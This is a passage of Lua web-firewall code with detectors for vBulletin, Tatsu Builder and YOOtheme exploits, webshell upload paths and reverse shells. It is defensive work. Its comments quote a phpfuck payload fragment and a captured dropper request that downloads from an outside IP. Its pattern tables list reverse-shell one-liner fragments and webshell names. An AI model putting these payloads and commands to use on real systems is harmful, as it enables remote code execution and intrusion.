-- router, after the attack on alfisti.gr (orion, 2026-12-22, ~440 POSTs to
-- /forum/index.php).
--
-- The field is read the way the sink reads it: decoded, then projected on
-- runMaths()'s own character set, so letters or spaces between the digits
-- hide nothing.
--   PAGE_FIELD  a field the stock templates do arithmetic on (a page number,
--               an index, a count) holds a bitwise operator, a call or a
--               string join. Its real value is a plain number.
--   PAYLOAD     any other field calls the result of an expression that both
--               joins digits and combines them bitwise, `(…(9).(1)^…)(…)`:
--               the only way to name a function with the sink's characters.
--               Mathematics in a post does not call such a group.
--   OVERSIZE    a POST on the route whose body the edge did not hold whole:
--               padding would hide the payload.
-- Keyed on the route, so a post or a search is never read by it: the path or
-- the `routestring` field the site's rewrite fills, as vBulletin's router
-- reads it (it starts with `ajax/render`, whatever ends that segment, and a
-- template name follows), so another application's `/ajax/renderForm` is not
-- it. That rewrite
-- (`^(.*)$ index.php?routestring=$1 [QSA]`) pastes the decoded path into the
-- query string, so a `%26` in the path starts a new field and a `%252F` is
-- still a slash (both checked on a live vBulletin 5.7.0). Residual: padding
-- that pushes `routestring` itself past the bytes the edge holds, on
-- index.php. The fix is vBulletin 6.2.2.
local RM_FIELDS = {}
for f in ([[pagenum pagenumber currentpage currentpagenumber totalpages
  contentpagenum idx index postindex commentindex count counter itemcount ctr
  depth currentdepth from total thispagetotal totalcount totalcount_1
  startertotalcount topindexfrom topindexto bottomindexfrom iteration
  loopiteration resultsperpage screennameindex subchannelsperrow cols monthnum
  timenow eventstartdate]]):gmatch("%S+") do RM_FIELDS[f] = true end

-- A PHP comment is made of characters the sink keeps: `f/**/()` is a call, and
-- `(1)./**/1` joins two strings where `(1).1` would be a decimal. So a comment
-- goes, and one right after a dot leaves a second dot, which reads as a join.
local function strip_comments(p)
  local i = p:find("/*", 1, true)
  if not i then return p end
  local out, from = {}, 1
  while i do
    out[#out + 1] = p:sub(from, i - 1)
    if i > 1 and p:byte(i - 1) == 46 then out[#out + 1] = "." end
    local _, e = p:find("*/", i + 2, true)
    if not e then return table.concat(out) end
    from = e + 1
    i = p:find("/*", from, true)
  end
  out[#out + 1] = p:sub(from)
  return table.concat(out)
end

-- Is a parenthesised group that holds a bitwise operator and a string join
-- (a `.` before anything but a digit: `.(`, `.-1`, `1...2`) called, `(…)(`? One pass, a stack of open groups; what a
-- group holds, the group around it holds too.
local function calls_built_name(p)
  if not p:find("[%^|&]") or not p:find(")(", 1, true)
     or not p:find("%.[(%-+.]") then
    return false
  end
  local op, join, n = {}, {}, 0
  local i = p:find("[()%^|&.]")
  while i do
    local c = p:byte(i)
    if c == 40 then                                      -- (
      n = n + 1
      op[n], join[n] = false, false
    elseif c == 41 then                                  -- )
      if n > 0 then
        local o, j = op[n], join[n]
        if o and j and p:byte(i + 1) == 40 then return true end
        n = n - 1
        if n > 0 then op[n], join[n] = op[n] or o, join[n] or j end
      end
    elseif n > 0 then
      if c ~= 46 then op[n] = true
      elseif p:find("^%.[(%-+.]", i) then join[n] = true end
    end
    i = p:find("[()%^|&.]", i + 1)
  end
  return false
end

-- The key's base name or any of its [sub-keys] is a number field. Any, not
-- the last: PHP stops at the first `]` that no `[` follows, so
-- `pagenav[pagenumber]x[y]` is still pagenav's pagenumber.
local function rm_number_field(k)
  if RM_FIELDS[lower(php_var_name(k))] then return true end
  local i = k:find("[", 1, true)
  while i do
    local e = k:find("]", i + 1, true)
    if not e then return false end
    if e - i <= 32 and RM_FIELDS[lower(k:sub(i + 1, e - 1))] then return true end
    i = k:find("[", e + 1, true)
  end
  return false
end

-- body_deferred: cfm.lua's first pass over a burn-in body (the second reads
-- it); body_unread: a gate that reads no body (the panel ports).
function _M.detect_cve_vbulletin_runmaths(uri, method, args, body, headers, _nab, body_deferred, body_unread)
  uri = uri or ""
  local lpath = lower(uri)
  if lpath:find("%", 1, true) then lpath = lower(url_decode_once(lpath)) end
  local route = lpath:find("/ajax/render[^/]*/[^/]") ~= nil
  if not route and not has(lpath, "ajax/render")
     and not field_gate_open(method, args, body, headers, _nab, "ajax/render", true) then
    return nil
  end
  local tag
  local function field(k, v, _, enc)
    if enc and v:find("[%%+]") then v = _form_unescape(v) end
    if not route and lower(v):find("^ajax/render[^/]*/[^/]") and php_var_name(k) == "routestring" then
      route = true
      return
    end
    if tag == "PAGE_FIELD" or not v:find("[%^|&(]") then return end
    local p = strip_comments((v:gsub("[^%+%-%*=/%(%)%d%^<>&|%.]", "")))
    if (p:find("[%^|&]") or p:find(")(", 1, true) or p:find(".(", 1, true)) and rm_number_field(k) then
      tag = "PAGE_FIELD"
    elseif not tag and calls_built_name(p) then
      tag = "PAYLOAD"
    end
  end
  local amp = uri:find("&", 1, true)
  if amp then each_form_pair(uri:sub(amp + 1), "args", field) end
  each_request_field(method, args, body, headers, field)
  if not route then return nil end
  if tag then return tag end
  if method == "post" and not body_deferred and not body_unread and body_was_cut(body or "", headers) then
    return "OVERSIZE"
  end
  return nil
end
end

-- Rule 10044: Tatsu Builder before 3.3.12, CVE-2021-25094 (unauthenticated
-- RCE). Its Typehub part registers wp_ajax_nopriv_add_custom_font, which
-- unzips $_FILES['file'] into wp-content/uploads/typehub/custom/<zip name>/
-- with no login, capability or nonce check, then deletes the folder if it
-- lists a file that is no font. The list leaves out dot-files, so a zip whose
-- entry is `.abcde.php` stays on disk. Read from typehub 2.0.4's
-- class-typehub-store.php, the public exploit (Exploit-DB 52260) and the
-- requests captured on orion (laicdesign.gr, 2026-12-03, nine zips from one
-- address: `cjcht.php`, `fvrbb.php.inc` and so on).
--
--   PHP_IN_ZIP  a PHP-executable name, .htaccess or .user.ini in the zip
--               (rule 414's scanner), whoever sends it: a font pack has none.
--   ANON        any other call without a wordpress_logged_in_ cookie. The
--               only page that sends this action is the plugin's own settings
--               screen in wp-admin.
--   CUT_PHP_IN_ZIP  the zip sent before the action, which then lies past the
--               bytes the edge reads: no action seen, no login cookie, a PHP
--               name in the zip. No visitor's form sends that.
--
-- The gate is the field, read as PHP reads it, on admin-ajax.php. Residual,
-- both by size: a junk field longer than the bytes the edge reads in front of
-- the rest, and a junk login cookie with a zip whose PHP entry lies past them
-- (a real font pack is larger than that too, so its size says nothing). The
-- ClamAV upload scan is behind it.
function _M.detect_cve_tatsu_font_upload(uri, method, args, body, headers, cookie, _nab, get_fields)
  if method ~= "post" then return nil end
  if not has(lower(uri or ""), "admin-ajax.php") then return nil end
  local cut = body_was_cut(body or "", headers)
  if not cut and not field_gate_open(method, args, body, headers, _nab, "add_custom_font", true) then return nil end
  local f = request_fields(method, args, body, headers, get_fields)
  local hit = false
  for _, a in ipairs(f.action or {}) do
    if a == "add_custom_font" then hit = true; break end
  end
  local anon = not has(lower(cookie or ""), "wordpress_logged_in_")
  if not hit then
    if cut and anon and #(f.action or {}) == 0 and _M.detect_upload_archive_php(body, headers) then
      return "CUT_PHP_IN_ZIP"
    end
    return nil
  end
  if _M.detect_upload_archive_php(body, headers) then return "PHP_IN_ZIP" end
  if anon then return "ANON" end
  return nil
end

-- Rule 10045: YOOtheme Pro for Joomla, CVE-2026-154967 (unauthenticated RCE;
-- 5.0.0-5.0.59 and 4.5.0-4.5.36, fixed in 5.0.60 / 4.5.38). Read from the
-- 5.0.58 / 5.0.59 code against 5.0.60, and from 35 payloads the exploit left
-- in the Joomla sessions of two sites on virgo (2026-12-26 / 27).
--   1. A guest opens the customizer page (`p=customizer`, com_ajax) and is
--      given a customizer session token.
--   2. POST to any page: `customizer` = base64 of a JSON config change,
--      `customizer_session` = that token. The change carries the GraphQL
--      directive `call`, which runs PHP. No PoC was public on 2026-12-27, so
--      neither this file nor the tests hold the payload's callable or layout.
-- The PHP is base64 inside base64, so 304, 331, 404 and 438 saw nothing.
--
--   CALL         in the decoded JSON, the string "call" as the name of an entry
--                of a `directives` list. The JSON is read as JSON, because every
--                looser reading failed: words anywhere (page text and scripts
--                hold them, next to a real `slice`), and escapes undone level by
--                level (2 % of random encodings of the exploit passed). `call`
--                is for YOOtheme's own schema files: of the 229 directives in
--                the stored layouts on virgo all were `slice`, and 5.0.60
--                ignores it.
--   PHP          a base64 `<?php` opener in the decoded JSON (the edge may
--                hold the payload only in part, with `call` past the cut).
--   GUEST_TOKEN  a customizer_session issued to user 0. The customizer is an
--                administrator's; 5.0.60 refuses such a token.
--   TOKEN        step 1: `p=customizer` outside the admin, without Joomla's
--                login-state cookie. cfm_waf.lua never takes it above
--                challenge_v2, and logonly for a client that holds a clearance
--                (LOW_RISK_AFTER_CLEARANCE): `?p=customizer` can be a page of
--                another application. On /administrator/ only without
--                `text/html` in Accept, where the vendor's redirect to the
--                login stands aside, and without a Joomla session cookie.
--
-- `customizer` is read as the theme reads it: $_POST only (php_request_fields),
-- every byte outside base64 dropped (Joomla's BASE64 filter), a non-strict
-- decode. The names alone are no marker: the real customizer posts both.
-- Residuals: markers past the bytes the edge reads (another field in front,
-- or padded JSON with the token after it or of the 5.0.58 form, which names no
-- user). On the token request only: a forged login or session cookie, a folder
-- named administrator in a front-end path, a multipart `p` with other bytes
-- inside the name.
do
  local FORM = { customizer = true, customizer_session = true }
  local PAGE = { p = true, option = true }

  local function joomla_base64(v)
    v = v:gsub("[^%w+/]", "")
    if #v % 4 == 1 then v = v:sub(1, -2) end
    return ngx.decode_base64(v .. ("="):rep(-#v % 4))
  end

  -- A value as Joomla's CMD filter leaves it.
  local function cmd_filter(v) return (v:gsub("[^%w_%.%-]", ""):gsub("^%.+", "")) end

  local function names(values, want, any_case)
    for _, v in ipairs(values or {}) do
      if cmd_filter(any_case and lower(v) or v) == want then return true end
    end
    return false
  end

  -- The customizer page as an administrator opens it: a page load, or any
  -- request with a Joomla session cookie (named by 32 hex digits).
  local SESSION_COOKIE = "%f[%x]" .. ("%x"):rep(32) .. "="
  local function admin_page(uri, f, headers, cookie)
    local path = lower(uri) .. "/"
    local at = path:find("/administrator/", 1, true)
    if at and not has(path:sub(1, at), ".php/") then
      return has(lower(header_string(headers["accept"] or headers["Accept"])), "text/html")
        or cookie:find(SESSION_COOKIE) ~= nil
    end
    at = path:find("/wp-admin/", 1, true)
    return at ~= nil and not has(path:sub(1, at), ".php/") and not names(f.option, "com_ajax", true)
  end

  -- A small JSON reader, since the edge's Lua may hold only the start of the
  -- text: it returns what it read up to a cut or an error (a decoder returns
  -- nothing). A string or a literal is a Lua string, an object or a list is
  -- { keys, values, object }. It may accept what PHP refuses, never the reverse.
  local BLANK, SHORT = "[^ \t\r\n,:]", { b = "\b", f = "\f", n = "\n", r = "\r", t = "\t" }
  local MAX_DEPTH, MAX_LEVELS = 600, 16  -- PHP stops at 512
  local function json_string(s, i)  -- i: past the opening quote
    local out, n = {}, 0
    while true do
      local j = s:find('["\\]', i)
      out[n + 1] = s:sub(i, (j or 0) - 1)
      if not j then return table.concat(out), #s + 1 end
      if s:byte(j) == 34 then return table.concat(out), j + 1 end
      local c = s:sub(j + 1, j + 1)
      if c == "u" then
        local h = s:match("^%x%x%x%x", j + 2)
        local b = h and tonumber(h, 16) or 128
        out[n + 2], i = b < 128 and string.char(b) or "?", j + 6
      else
        out[n + 2], i = SHORT[c] or c, j + 2
      end
      n = n + 2
    end
  end
  local function json_value(s, i, depth)
    i = s:find(BLANK, i)
    if not i or depth > MAX_DEPTH then return nil, #s + 1 end
    local c = s:sub(i, i)
    if c == '"' then return json_string(s, i + 1) end
    if c ~= "{" and c ~= "[" then
      local e = s:match('^[^%s,:"%[%]{}]+()', i)
      if not e then return nil, #s + 1 end
      return s:sub(i, e - 1), e
    end
    local keys, vals, n = {}, {}, 0
    i = i + 1
    while true do
      i = s:find(BLANK, i)
      if not i then break end
      local at, k = s:sub(i, i), tostring(n)
      if at == "}" or at == "]" then return { keys, vals, c == "{" }, i + 1 end
      if c == "{" then
        if at ~= '"' then break end
        k, i = json_string(s, i + 1)
      end
      local v
      v, i = json_value(s, i, depth + 1)
      if v == nil then break end
      n = n + 1
      keys[n], vals[n] = k, v
    end
    return { keys, vals, c == "{" }, #s + 1
  end

  -- True for the string "call" as the `name` of an entry of `directives`. up2,
  -- up1 and key are the last three parts of v's place (ANY: one not known,
  -- which may be either name). A string that holds JSON
  -- goes to `more`, to be read in place: the theme's builder decodes a layout
  -- node given as one. (Not by recursion: MAX_LEVELS strings of MAX_DEPTH lists
  -- overflow the Lua stack, and a check that raises lets the request through.)
  local ANY = {}
  local function calls(v, up2, up1, key, level, more)
    if type(v) == "string" then
      if v == "call" then return (key == "name" or key == ANY) and (up2 == "directives" or up2 == ANY) end
      if v:find('^[ \t\r\n]*[%[{"]') then more[#more + 1] = { v, up2, up1, key, level + 1 } end
      return false
    end
    for n, k in ipairs(v[1]) do
      if calls(v[2][n], up1, key, k, level, more) then return true end
    end
    return false
  end

  -- The last three parts of a change's path, as the theme makes them: PHP's
  -- implode('.') of the list, exploded at the dots. A number counts as one part,
  -- never one of the two names. The customizer sends a list; of an object no
  -- part is taken for known (a string, PHP 8 refuses).
  local function place(p)
    if p[3] then return ANY, ANY, ANY end
    local a, b, c
    for _, part in ipairs(p[2]) do
      if type(part) ~= "string" or part:find("^%-?%d[%d.eE+-]*$") then
        a, b, c = b, c, "0"
      else
        for word in (part .. "."):gmatch("([^.]*)%.") do a, b, c = b, c, word end
      end
    end
    return a, b, c
  end

  -- `config` is a list of changes { path, value }: the path is the value's
  -- place, so a second change can name the directive of a first one. Past
  -- MAX_LEVELS strings, one in the other, it is no layout: a hit.
  local function names_call(raw)
    if not has(raw, "call") and not has(raw, "\\") then return false end
    local root, more = json_value(raw, 1, 1), {}
    if type(root) ~= "table" then return false end
    for n, k in ipairs(root[1]) do
      local v = root[2][n]
      if k == "config" and type(v) == "table" then
        for _, change in ipairs(v[2]) do
          local a, b, c
          if type(change) == "table" then
            for m, ck in ipairs(change[1]) do
              local p = change[2][m]
              if ck == "path" and type(p) == "table" then a, b, c = place(p) end
            end
            for m, ck in ipairs(change[1]) do
              if ck ~= "path" and calls(change[2][m], a, b, c, 0, more) then return true end
            end
          end
        end
      elseif calls(v, nil, nil, k, 0, more) then
        return true
      end
    end
    local n = 1
    while more[n] do
      local text, up2, up1, key, level = unpack(more[n], 1, 5)
      if level > MAX_LEVELS then return true end
      if calls(json_value(text, 1, 1) or "", up2, up1, key, level, more) then return true end
      more[n], n = false, n + 1
    end
    return false
  end

  function _M.detect_cve_yootheme_customizer(uri, method, args, body, headers, cookie, _nab)
    args, body, headers, cookie = args or "", body or "", headers or {}, cookie or ""
    if method == "post" and field_gate_open(method, args, body, headers, _nab, "customizer") then
      local f = _M.php_request_fields(method, "", body, headers, FORM)
      local php = false
      for _, v in ipairs(f.customizer or {}) do
        local d = joomla_base64(v)
        if d and d:find("^[ \t\r\n]*{") then  -- JSON's blanks: %s takes more than the reader does
          if names_call(d) then return "CALL" end
          d = util.json_unescape_ascii(d)
          php = php or d:find("[^%w+/]PD9waHA") ~= nil
        end
      end
      if php then return "PHP" end
      for _, v in ipairs(f.customizer_session or {}) do
        if cmd_filter(v):find("^%w+_0+_%x+$") then return "GUEST_TOKEN" end
      end
    end
    -- The cheap gate: a `p` key, or (a multipart body) the page's name.
    local in_args = has(args, "p=") or has(args, "%70")
    local in_body = method == "post" and body ~= "" and (not _nab or has(_nab, "customizer") or _nab:find("&[ +]*p=") ~= nil)
    if in_args or in_body then
      local f = _M.php_request_fields(method, args, in_body and body or "", headers, PAGE)
      if names(f.p, "customizer") and not admin_page(uri or "", f, headers, cookie)
         and not has(cookie, "joomla_user_state=logged_in") then
        return "TOKEN"
      end
    end
    return nil
  end
end

-- phpfuck / numeric-XOR obfuscation blob detector, used by the generic
-- obfuscation rule (439, logonly). Matches the INVARIANT shape of a PHP payload
-- built to survive an eval() sink that permits only digits and arithmetic/
-- bitwise operators (the vBulletin runMaths() / CVE-2026-61511 technique and any
-- similar restricted-charset eval sink), e.g.
--   ((((999…).(9))^((2).(0).(4)))^((8).(6).(((9).(9))^((9).(9)))))((6).(5))…
-- where each ASCII byte is XOR-built from parenthesised digit literals.
--
-- HISTORY — this rule shipped alongside an endpoint-anchored, block-tier CVE
-- rule (10015) that was REMOVED after a third adversarial round: keeping the
-- no-op operators (`+ * / |`) in the run charset (to resist `+0`-style
-- interspersing) let form-urlencoded SPACES — sent on the wire as `+`, which
-- `normalize` does not turn back into a space — bridge an ordinary spaced math
-- post (`(1.5)^2 + (2.5)^2 + …`) into one qualifying run, FALSE-POSITIVE-BANNING
-- a real forum user at the block tier. The block rule was judged too dangerous
-- for a forum host and deleted; only this logonly detector remains.
--
-- So the run charset is the TIGHT `[0-9().^]` (core phpfuck only): any operator
-- or space FRAGMENTS the run, so ordinary math/code — which is full of
-- operators, spaces (→`+`), and letters — never scores. The cost is accepted,
-- documented residuals for this logonly rule: interspersing no-op operators
-- (`+0`) OR sink-stripped chars (letters/spaces) evades. Both are fine here —
-- the real defence against runMaths RCE is patching vBulletin; this rule is
-- best-effort visibility, never an enforcement gate.
--
-- Requiring a SINGLE contiguous run to carry ALL THREE tokens (nested parens
-- AND XOR carets AND concatenation dots) is the FP guard: legitimate content
-- separates them (XOR masks have no dots, float lists have no carets), phpfuck
-- interleaves all three at hundreds-of-each scale. min_concat is the minimum
-- concatenation-DOT count.
local function has_phpfuck_blob(s, min_len, min_caret, min_concat)
  if not s or s == "" then return false end
  min_len    = min_len    or 40
  min_caret  = min_caret  or 3
  min_concat = min_concat or 3
  -- Literal prefilter: a hit needs a run carrying min_caret (>=1) '^' chars, so
  -- when the whole string has no '^' at all no run can qualify — skip the gmatch
  -- over every [0-9().^] run (JSON-number-heavy bodies produce many). Guarded on
  -- min_caret>=1 so it stays correct for any caller; behaviour-identical.
  if min_caret >= 1 and not has(s, "^") then return false end
  for run in s:gmatch("[0-9%(%)%.%^]+") do
    if #run >= min_len then
      local carets = select(2, run:gsub("%^", ""))
      if carets >= min_caret then
        local dots = select(2, run:gsub("%.", ""))
        if dots >= min_concat then
          local parens = select(2, run:gsub("%(", ""))
          if parens >= 10 then
            return true
          end
        end
      end
    end
  end
  return false
end

-- [top-4c] Obfuscation scorer for raw POST bodies (forms, JSON, text, XML).
-- Catches JS/PHP payload delivery that bypasses detect_b64_injection by using
-- client-side decode (atob+XOR+new Function) instead of PHP-side base64_decode.
-- Multipart uploads are intentionally excluded here; they are covered by the
-- dedicated detect_upload_obfuscation below to keep log tags distinct.
function _M.detect_script_obfuscation(body, headers)
  if not body or body == "" then return nil end

  headers = headers or {}
  local ct = lower(headers["content-type"] or headers["Content-Type"] or "")

  -- Only scan textual / structured body types; skip multipart (handled separately)
  if ct ~= ""
     and not has(ct, "application/x-www-form-urlencoded")
     and not has(ct, "application/json")
     and not has(ct, "text/")
     and not has(ct, "application/xml") then
    return nil
  end

  local s = lower(cap(body, tonumber(CFG.script_obfuscation_max_scan_len) or 8192))
  return score_obfuscation_blob(s, tonumber(CFG.script_obfuscation_min_score) or 6)
end

-- [top-4d] Obfuscation scorer for multipart uploaded file content.
-- Catches obfuscated payloads (e.g. base64+XOR+new Function bundles) uploaded
-- inside plugin/archive slots.  Complements detect_upload_content's byte-exact
-- checks with a scored heuristic path.
function _M.detect_upload_obfuscation(body, headers)
  if not body or body == "" then return nil end

  headers = headers or {}
  local ct = lower(headers["content-type"] or headers["Content-Type"] or "")
  if not has(ct, "multipart/form-data") then return nil end

  local s = lower(cap(body, tonumber(CFG.upload_obfuscation_max_scan_len) or 8192))
  return score_obfuscation_blob(s, tonumber(CFG.upload_obfuscation_min_score) or 6)
end

-- ─────────────────────────────────────────────────────────────────────────────
-- PHASE 1 — webshell delivery + reverse shell + webshell ping (W1 / R1 / B5)
--
-- Landed at logonly per the rollout playbook in docs/waf.md, then promoted on a
-- one-week `cfm webtop waf hit-rates` sample: the webshell drop-path (W1) and
-- ping (B5) rules now ship at `challenge`, and the proper-noun subset of drop
-- names ships at `block` (rule 413). Promote further only on fresh evidence.
-- ─────────────────────────────────────────────────────────────────────────────

-- Webshell drop-name basenames are matched on the URI's final path segment
-- (after the last "/", before "?"), so legitimate paths like
-- `/help/r57.php-explained.html` don't trigger. New entries: append the
-- lowered basename to the appropriate set. Don't include path prefixes
-- (e.g. `/uploads/c99.php` would never match — `c99.php` is what we test).
--
-- The list is split by confidence into two tiers (mirrors the 437/438 split):
--
--   WEBSHELL_NAMES_KNOWN — proper-noun webshell/tool names with essentially
--   zero legitimate use (c99, r57, wso, b374k, indoxploit, p0wny, aspxspy,
--   jspspy, …). A request for one of these at any path is a drop probe.
--   Routed to rule 413 (`rule_webshell_path_known`), block-tier.
--
--   WEBSHELL_NAMES — generic / ambiguous names that are OVERWHELMINGLY attack
--   probes but carry a residual false-positive tail: `adminer.php` (a real DB
--   tool), `alfa.php` (the ALFA shell, but "alfa" is a real word/brand), and
--   short numeric/single-letter names (`1.php`, `x.php`, `a.php`, `shell.php`,
--   `cmd.jsp`) that can be a developer's scratch file. Routed to rule 410
--   (`rule_webshell_path`), challenge-tier. NOTE: WAF_WEBSHELL is a high-risk
--   reason, so this challenge is only recoverable for an as-yet-uncleared
--   client — a client already holding a clearance cookie has its 410 challenge
--   converted to block (post_clearance_action). An automated dropper is stopped
--   either way.
local WEBSHELL_NAMES_KNOWN = {
  ["c99.php"]            = true,
  ["c99shell.php"]       = true,
  ["r57.php"]            = true,
  ["r57shell.php"]       = true,
  ["b374k.php"]          = true,
  ["wso.php"]            = true,
  ["wsoshell.php"]       = true,
  ["ws0.php"]            = true,  -- wso/wso-shell variant, not generic "ws"
  ["webshell.php"]       = true,
  ["minishell.php"]      = true,
  ["p0wny.php"]          = true,
  ["p0wny-shell.php"]    = true,
  ["alfashell.php"]      = true,  -- unambiguous; bare alfa.php is challenge-tier (below)
  ["indoxploit.php"]     = true,
  ["aspxspy.aspx"]       = true,
  ["aspxshell.aspx"]     = true,
  ["jspspy.jsp"]         = true,
  ["jshell.jsp"]         = true,
}

local WEBSHELL_NAMES = {
  ["adminer.php"]        = true,  -- legit DB tool; challenge, never hard-block
  ["alfa.php"]           = true,  -- ALFA TEaM shell, but "alfa" is a real word/brand (Alfa Romeo/Insurance, alpha) → challenge, not block
  ["shell.php"]          = true,
  ["mini.php"]           = true,
  ["ws.php"]             = true,
  ["x.php"]              = true,
  ["xx.php"]             = true,
  ["xxx.php"]            = true,
  ["1.php"]              = true,
  ["2.php"]              = true,
  ["3.php"]              = true,
  ["a.php"]              = true,
  ["cmd.aspx"]           = true,
  ["cmd.jsp"]            = true,
}

-- [W1] Webshell drop path. Returns "PATH:<basename>", is_known on hit; nil on
-- miss. `is_known` is true for the block-tier proper-noun set, false for the
-- ambiguous challenge-tier set — the caller picks the rule id / mode from it.
-- Pure URI inspection — no body, headers, or normalisation beyond lower().
-- Cost: one lower() + a single string.match for the basename + set lookups.
function _M.detect_webshell_path(uri)
  if not uri or uri == "" then return nil end

  -- Strip query and fragment, isolate basename. lower() last so the table
  -- keys can be lowercase only.
  local path = uri:match("^([^?#]+)") or uri
  local base = (path:match("^.*/(.*)$") or path)
  if not base or base == "" then return nil end
  base = lower(base)

  if WEBSHELL_NAMES_KNOWN[base] then
    return "PATH:" .. base, true
  end
  if WEBSHELL_NAMES[base] then
    return "PATH:" .. base, false
  end
  return nil
end

-- detect_plugin_dropper_cmd: the command call of a fake-plugin dropper, made
-- straight to the plugin's own PHP file once the upload has landed (vol2.gr on
-- titan, 2026-11-04, from the IP that had just logged in with a stolen
-- password and uploaded the plugin):
--   GET /wp-content/plugins/wp-m9xxwfjz24/wp-m9xxwfjz24.php?task=download&url=http://151.245.195.51/bog
--   GET /wp-content/plugins/wp-m9xxwfjz24/wp-m9xxwfjz24.php?task=run
-- Not one request to a PHP file under plugins/ or mu-plugins/ carried a
-- `task` field in the October / November domlogs of seven nodes outside that
-- attack, so the field on that path is the marker: `task=download` with a
-- `url` field holding a URL ("DOWNLOAD"), or `task=run` ("RUN"). Fields are
-- read as PHP registers them ($_GET, and $_POST for a form body: a backdoor
-- reads $_REQUEST as often as $_GET), every value tested, case and blanks
-- ignored (the safe side). PATH_INFO after the .php still runs that file.
-- A form body padded past waf_body_max_len is not read whole, so only the
-- query is certain
-- (docs/waf.md, rule 440 "Not covered").
do
  local DROPPER_FIELDS = { task = true, url = true }
  -- The script PHP runs must be the file under the plugin directory: a .php
  -- before that segment (`/index.php/wp-content/plugins/…`) is a front
  -- controller with PATH_INFO, not a plugin file.
  local function plugin_php_path(uri)
    local p = lower(uri or "")
    local a = p:find("/wp-content/plugins/", 1, true)
    local b = p:find("/wp-content/mu-plugins/", 1, true)
    local s = (a and b) and math.min(a, b) or a or b
    if not s then return false end
    if p:sub(1, s):find("%.php") then return false end
    local rest = p:sub(s)
    return rest:find("%.php$") ~= nil or rest:find("%.php/") ~= nil
  end
  local function norm(v) return lower((tostring(v or ""):gsub("^%s+", ""):gsub("%s+$", ""))) end
  function _M.detect_plugin_dropper_cmd(uri, method, args, body, headers)
    if not plugin_php_path(uri) then return nil end
    if (args == nil or args == "") and (body == nil or body == "") then return nil end
    local f = _M.php_request_fields(lower(method or "get"), args or "", body or "", headers or {}, DROPPER_FIELDS)
    local tasks = f.task
    if not tasks then return nil end
    local has_url = false
    for _, u in ipairs(f.url or {}) do
      if norm(u):find("^[a-z][a-z0-9+.-]*://") then has_url = true; break end
    end
    local run = false
    for _, t in ipairs(tasks) do
      t = norm(t)
      if t == "download" and has_url then return "DOWNLOAD" end
      if t == "run" then run = true end
    end
    if run then return "RUN" end
    return nil
  end
end

-- REVERSE_SHELL_PATTERNS — literal substrings of well-known reverse-shell
-- one-liners. Each entry is { needle, tag }. The needles are intentionally
-- specific (multi-token) so they don't match prose like "import socket"
-- alone in a forum post body.
--
-- Sources: PayloadsAllTheThings reverse-shell cheatsheet, GTFOBins,
-- HighOn.Coffee one-liners, observed AbuseIPDB samples 2026-04..05.
-- Patterns are deliberately multi-token so they don't fire on prose like
-- "import socket" or "fsockopen(" alone (both common in tutorial pages that
-- get scraped through the proxy). Each entry must contain at least one
-- shell metacharacter or argument that signals invocation, not just the API
-- name.
local REVERSE_SHELL_PATTERNS = {
  -- bash /dev/tcp redirection — "bash -i >& /dev/tcp/host/port" and variants.
  { "bash -i >& /dev/tcp/",                  "BASH_TCP" },
  { "bash -i >&/dev/tcp/",                   "BASH_TCP" },
  { "bash -i &>/dev/tcp/",                   "BASH_TCP" },
  { "exec 196<>/dev/tcp/",                   "BASH_FD_TCP" },
  { "exec 5<>/dev/tcp/",                     "BASH_FD_TCP" },

  -- Plain /dev/tcp redirection (file-descriptor variant); the leading "/"
  -- byte avoids matching prose "dev/tcp" mentions.
  { ">/dev/tcp/",                            "DEV_TCP_REDIR" },
  { "</dev/tcp/",                            "DEV_TCP_REDIR" },

  -- python -c reverse shells. Both quote styles (the proxy also sees URL-
  -- decoded variants thanks to scan_str's double-decode).
  { "python -c 'import socket",              "PY_SOCKET" },
  { 'python -c "import socket',              "PY_SOCKET" },
  { "python3 -c 'import socket",             "PY_SOCKET" },
  { 'python3 -c "import socket',             "PY_SOCKET" },
  { "import pty;pty.spawn",                  "PY_PTY" },

  -- perl / ruby one-liners.
  { "perl -e 'use socket",                   "PERL_SOCKET" },
  { 'perl -e "use socket',                   "PERL_SOCKET" },
  { "ruby -rsocket -e",                      "RUBY_SOCKET" },

  -- netcat / ncat / socat with the invocation flags that turn them into
  -- reverse shells. Bare "nc" is too common to match alone.
  { "nc -e /bin/",                           "NC_EXEC" },
  { "ncat -e /bin/",                         "NCAT_EXEC" },
  { "nc.traditional -e",                     "NC_EXEC" },
  { "socat tcp-connect:",                    "SOCAT_CONNECT" },
  { "socat exec:",                           "SOCAT_EXEC" },
  { "socat openssl-connect:",                "SOCAT_TLS" },

  -- mkfifo named-pipe + reverse-shell trick.
  { "mkfifo /tmp/",                          "MKFIFO_PIPE" },

  -- powershell reverse shell + IEX-WebClient downloader.
  { "iex(new-object net.webclient",                       "PS_IEX_WEBCLIENT" },
  { "$client = new-object system.net.sockets.tcpclient",  "PS_TCPCLIENT" },
}

-- [R1] Reverse-shell payload. Searches uri/args/body for any of the literal
-- one-liners above. Returns the matching tag ("BASH_TCP", "PY_SOCKET", …) or
-- nil. Body is body-capped to CFG.max_scan_len like other detectors.
--
-- Note on FP: a few patterns ("/bin/sh -i", "fsockopen(", "/dev/tcp/")
-- could appear in legitimate documentation/code-paste sites. The detector
-- ships at logonly so the hit-rate sampler quantifies that before any
-- promotion; if a specific tag is noisy it can be removed from the table
-- without renumbering rule_id 322.
function _M.detect_reverse_shell(uri, args, body, _s, _bl)
  -- Combined args+body+uri scan string (already normalised + lowered for
  -- uri/args; body is added raw and lowered here).
  local scan_ua = _s or scan_str(uri, args)

  -- Body inspection: the engine doesn't gate this rule on body_inspect_ok
  -- because reverse-shell strings can also arrive in GET args. When body is
  -- present, fold a capped+lowered slice into the search string. _bl is the
  -- per-request memoized lower(cap(body,max_scan_len)) (audit F59) — five RCE
  -- detectors share it instead of each rebuilding it.
  local s
  if body and body ~= "" then
    s = scan_ua .. " " .. (_bl or lower(cap(body, CFG.max_scan_len)))
  else
    s = scan_ua
  end

  for i = 1, #REVERSE_SHELL_PATTERNS do
    local p = REVERSE_SHELL_PATTERNS[i]
    if has(s, p[1]) then
      return p[2]
    end
  end
  return nil
end

-- Shared helper for the Phase 2 RCE-marker detectors (R2/R3/R4). Builds
-- the same uri+args+body lowered scan string and walks a {needle, tag}
-- table. Kept local because it leaks the body cap policy: we cap body at
-- CFG.max_scan_len (same as detect_reverse_shell) rather than the larger
-- per-detector limits other body scanners use, since the patterns we look
-- for are shell one-liners that fit comfortably in 2 KB.
local function search_rce_markers(uri, args, body, scan_ua, patterns, _bl)
  local s
  if body and body ~= "" then
    s = scan_ua .. " " .. (_bl or lower(cap(body, CFG.max_scan_len)))
  else
